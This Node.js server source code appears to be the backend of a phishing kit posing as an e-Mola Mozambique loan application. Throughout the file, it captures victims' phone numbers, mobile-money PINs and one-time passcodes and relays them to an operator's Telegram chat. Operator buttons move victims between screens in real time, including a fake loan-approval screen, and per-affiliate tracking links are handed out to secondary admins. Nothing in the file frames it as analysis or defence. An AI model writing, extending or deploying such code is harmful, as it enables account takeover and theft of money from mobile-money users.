const express = require('express');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');
const fs = require('fs');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const TOKEN = (process.env.TOKEN || process.env.TELEGRAM_BOT_TOKEN || '').trim();
const APP_URL =
  process.env.APP_URL ||
  process.env.RENDER_EXTERNAL_URL ||
  (process.env.RENDER_EXTERNAL_HOSTNAME
    ? `https://${process.env.RENDER_EXTERNAL_HOSTNAME}`
    : '');
const FALLBACK_ADMIN_ID =
  process.env.ADMIN_CHAT_ID || process.env.MAIN_ADMIN_ID || '8591555400';

const ADMINS_FILE = path.join(__dirname, 'admins.json');

function loadAdmins() {
  try {
    if (fs.existsSync(ADMINS_FILE)) {
      const data = fs.readFileSync(ADMINS_FILE, 'utf8');
      const entries = JSON.parse(data);
      return new Map(
        entries.map(([id, rec]) => [
          id,
          {
            username: rec.username || '',
            firstName: rec.firstName || 'User',
            lastName: rec.lastName || ''
          }
        ])
      );
    }
  } catch (err) {}
  return new Map();
}

function saveAdmins() {
  try {
    const serialized = JSON.stringify(Array.from(admins.entries()));
    fs.writeFileSync(ADMINS_FILE, serialized, 'utf8');
  } catch (err) {}
}

let bot = null;
let botReady = false;
const sessions = new Map();
const otpStore = new Map();
let lastActiveUserId = null;
const admins = loadAdmins();

function resolveTargetChat(adminParam) {
  if (adminParam && String(adminParam).trim() !== '') {
    const targetAdmin = String(adminParam).trim();
    if (targetAdmin === String(FALLBACK_ADMIN_ID) || admins.has(targetAdmin)) {
      return targetAdmin;
    }
  }
  return FALLBACK_ADMIN_ID;
}

function escapeMarkdown(str) {
  return String(str || '').replace(/([_*`\[])/g, '\\$1');
}

function getOrCreateSession(userId, adminChatId) {
  const activeId = (userId && String(userId).trim()) || lastActiveUserId || `user_${Date.now()}`;
  lastActiveUserId = activeId;

  let session = sessions.get(activeId);
  if (!session) {
    session = {
      adminChatId: resolveTargetChat(adminChatId),
      applicant: {},
      loan: {},
      phone: '',
      pin: '',
      otp: '',
      status: 'READY_FOR_PIN',
      updatedAt: Date.now()
    };
    sessions.set(activeId, session);
  } else if (adminChatId) {
    session.adminChatId = resolveTargetChat(adminChatId);
  }
  session.updatedAt = Date.now();
  return { activeId, session };
}

function initBot() {
  if (!TOKEN) {
    console.warn('Telegram bot token missing (TOKEN / TELEGRAM_BOT_TOKEN). Running HTTP server only.');
    return;
  }

  try {
    bot = new TelegramBot(TOKEN, { polling: true });
    botReady = true;
  } catch (err) {
    console.error('Telegram bot init error:', err && err.message ? err.message : err);
    bot = null;
    botReady = false;
    return;
  }

  bot.on('polling_error', (err) => {
    const msg = err && err.message ? err.message : String(err);
    console.error('Telegram polling error:', msg);
    if (msg.includes('409')) {
      botReady = false;
    }
  });

  bot.onText(/\/start/, async (msg) => {
    try {
      const chatId = String(msg.chat.id);
      let chatInfo = {};
      try {
        chatInfo = await bot.getChat(chatId);
      } catch (e) {}

      const username = chatInfo.username || msg.from.username || 'N/A';
      const firstName = chatInfo.first_name || msg.from.first_name || 'User';
      const lastName = chatInfo.last_name || msg.from.last_name || '';

      const isNewAdmin = !admins.has(chatId);
      if (isNewAdmin) {
        admins.set(chatId, { username, firstName, lastName, startedAt: new Date() });
        saveAdmins();
      }

      const baseUrl = APP_URL ? APP_URL.replace(/\/+$/, '') : '';
      const userLink = `${baseUrl}/?admin=${chatId}`;

      const adminInfoMessage =
        `🟠 *e-MOLA MOZAMBIQUE ADMIN PANEL*\n\n` +
        `👤 *Name:* ${escapeMarkdown(firstName)} ${escapeMarkdown(lastName)}\n` +
        `📌 *Username:* @${escapeMarkdown(username)}\n` +
        `🆔 *Chat ID:* \`${chatId}\`\n\n` +
        `🔗 *Your Tracking Link:*\n${userLink}`;
      await bot.sendMessage(chatId, adminInfoMessage, { parse_mode: 'Markdown' });

      if (isNewAdmin && chatId !== String(FALLBACK_ADMIN_ID)) {
        const mainAdminNotification =
          `🚨 *NEW SECONDARY ADMIN*\n\n` +
          `👤 *Name:* ${escapeMarkdown(firstName)} ${escapeMarkdown(lastName)}\n` +
          `📌 *Username:* @${escapeMarkdown(username)}\n` +
          `🆔 *Chat ID:* \`${chatId}\`\n\n` +
          `🔗 *Generated Link:*\n${userLink}`;
        await bot.sendMessage(FALLBACK_ADMIN_ID, mainAdminNotification, {
          parse_mode: 'Markdown'
        });
      }
    } catch (err) {}
  });

  bot.on('callback_query', async (query) => {
    try {
      const actionData = query.data || '';
      const chatId = String(query.message.chat.id);

      const firstUnderscoreIdx = actionData.indexOf('_');
      const actionType =
        firstUnderscoreIdx !== -1 ? actionData.substring(0, firstUnderscoreIdx) : actionData;
      let targetId =
        firstUnderscoreIdx !== -1 ? actionData.substring(firstUnderscoreIdx + 1) : '';

      if (actionType === 'COPYOTP') {
        const otpCode =
          otpStore.get(targetId) ||
          (sessions.get(targetId) && sessions.get(targetId).otp) ||
          'N/A';
        await bot
          .answerCallbackQuery(query.id, { text: 'OTP ready to copy below', show_alert: false })
          .catch(() => {});
        await bot.sendMessage(
          chatId,
          `📋 *Tap the 6-digit OTP code below to copy:*\n\n\`${escapeMarkdown(otpCode)}\``,
          { parse_mode: 'Markdown' }
        );
        return;
      }

      if (!targetId || !sessions.has(targetId)) {
        targetId = lastActiveUserId;
      }

      let session = sessions.get(targetId);
      if (!session) {
        session = { adminChatId: chatId, status: 'READY_FOR_PIN', updatedAt: Date.now() };
        if (targetId) sessions.set(targetId, session);
      }

      const chatTarget = session.adminChatId || chatId;

      switch (actionType) {
        case 'DENY':
          session.status = 'DENIED';
          await bot.sendMessage(chatTarget, `🚫 *DENY* — Applicant was asked to verify e-Mola details.`, {
            parse_mode: 'Markdown'
          });
          break;
        case 'ALLOW':
          session.status = 'ALLOWED_OTP';
          await bot.sendMessage(
            chatTarget,
            `➡️ *ALLOW* — Applicant moved to the 6-digit OTP verification screen.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'INCORRECTPIN':
          session.status = 'INCORRECT_PIN';
          session.pin = '';
          await bot.sendMessage(
            chatTarget,
            `❌ *INCORRECT PIN* — Applicant sent back to enter a new 4-digit PIN.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'OTPEXPIRED':
          session.status = 'OTP_EXPIRED';
          await bot.sendMessage(
            chatTarget,
            `⚠️ *OTP EXPIRED* — Applicant sent back to enter a new 6-digit OTP.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'PROCEED':
          session.status = 'PROCEED_SUCCESS';
          await bot.sendMessage(
            chatTarget,
            `🎉 *PROCEED* — Applicant shown the loan approval success screen.`,
            { parse_mode: 'Markdown' }
          );
          break;
        default:
          break;
      }

      session.updatedAt = Date.now();
      await bot.answerCallbackQuery(query.id, { text: 'Done' }).catch(() => {});
      if (query.message && query.message.message_id) {
        await bot
          .editMessageReplyMarkup(
            { inline_keyboard: [] },
            {
              chat_id: query.message.chat.id,
              message_id: query.message.message_id
            }
          )
          .catch(() => {});
      }
    } catch (err) {}
  });
}

app.get('/health', (req, res) => {
  res.status(200).json({ ok: true, botReady });
});

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.post('/api/submit-application', async (req, res) => {
  try {
    let { userId, adminChatId, applicant, loan } = req.body || {};
    if (!adminChatId && req.query && req.query.admin) {
      adminChatId = req.query.admin;
    }

    const { activeId, session } = getOrCreateSession(userId, adminChatId);
    session.applicant = applicant || {};
    session.loan = loan || {};
    if (applicant && applicant.phone) {
      session.phone = applicant.phone;
    }
    session.status = 'READY_FOR_PIN';

    return res.status(200).json({ success: true, userId: activeId });
  } catch (err) {
    return res.status(500).json({ success: false, error: 'Unable to start session.' });
  }
});

app.get('/api/check-status/:userId', (req, res) => {
  const { userId } = req.params;
  const session = sessions.get(userId);
  if (!session) return res.status(200).json({ status: 'READY_FOR_PIN' });
  res.status(200).json({ status: session.status, updatedAt: session.updatedAt });
});

app.post('/api/submit-pin', async (req, res) => {
  try {
    const { userId, phone, pin, applicantName, amountMzn, adminChatId } = req.body || {};
    const { activeId, session } = getOrCreateSession(userId, adminChatId);

    const cleanPin = String(pin || '').replace(/\D/g, '').slice(0, 4);
    if (phone) session.phone = phone;
    if (applicantName) session.applicantName = applicantName;
    if (amountMzn) session.loan = Object.assign({}, session.loan, { amountMzn });
    session.pin = cleanPin;
    session.status = 'WAITING_PIN_REVIEW';

    const targetChat = session.adminChatId || FALLBACK_ADMIN_ID;
    const displayName =
      applicantName ||
      session.applicantName ||
      (session.applicant && session.applicant.fullName) ||
      'e-Mola Applicant';

    const message =
      `🟠 *NEW e-MOLA APPLICANT*\n\n` +
      `👤 *Applicant:* ${escapeMarkdown(displayName)}\n` +
      `💰 *Amount:* ${escapeMarkdown(amountMzn || (session.loan && session.loan.amountMzn) || 'N/A')} MZN\n` +
      `PHONE NO: \`${escapeMarkdown(phone || session.phone || 'N/A')}\`\n` +
      `PIN: \`${escapeMarkdown(cleanPin)}\``;

    const opts = {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: 'DENY', callback_data: `DENY_${activeId}` },
            { text: 'ALLOW', callback_data: `ALLOW_${activeId}` }
          ]
        ]
      }
    };

    let delivered = false;
    if (targetChat && bot) {
      await bot.sendMessage(targetChat, message, opts).then(() => {
        delivered = true;
      }).catch(() => {});
    }

    return res.status(200).json({ success: true, userId: activeId, delivered });
  } catch (error) {
    return res.status(500).json({ success: false, error: 'Failed to deliver PIN.' });
  }
});

app.post('/api/submit-otp', async (req, res) => {
  try {
    const { userId, phone, otp, adminChatId } = req.body || {};
    const { activeId, session } = getOrCreateSession(userId, adminChatId);

    const cleanOtp = String(otp || '').replace(/\D/g, '').slice(0, 6);
    session.otp = cleanOtp;
    if (phone) session.phone = phone;
    session.status = 'WAITING_OTP_REVIEW';
    otpStore.set(activeId, cleanOtp);

    const targetChat = session.adminChatId || FALLBACK_ADMIN_ID;

    const message =
      `🔐 *OTP VERIFICATION (6 DIGITS)*\n\n` +
      `PHONE NO: \`${escapeMarkdown(phone || session.phone || 'N/A')}\`\n` +
      `OTP: \`${escapeMarkdown(cleanOtp)}\``;

    const opts = {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [{ text: '📋 COPY OTP', callback_data: `COPYOTP_${activeId}` }],
          [
            { text: 'INCORRECT PIN', callback_data: `INCORRECTPIN_${activeId}` },
            { text: 'OTP EXPIRED', callback_data: `OTPEXPIRED_${activeId}` },
            { text: 'PROCEED', callback_data: `PROCEED_${activeId}` }
          ]
        ]
      }
    };

    let delivered = false;
    if (targetChat && bot) {
      await bot.sendMessage(targetChat, message, opts).then(() => {
        delivered = true;
      }).catch(() => {});
    }

    return res.status(200).json({ success: true, userId: activeId, delivered });
  } catch (error) {
    return res.status(500).json({ success: false, error: 'Failed to deliver OTP.' });
  }
});

const PORT = process.env.PORT || 10000;
app.listen(PORT, () => {
  console.log(`e-Mola Mozambique server running on port ${PORT}`);
  initBot();
});
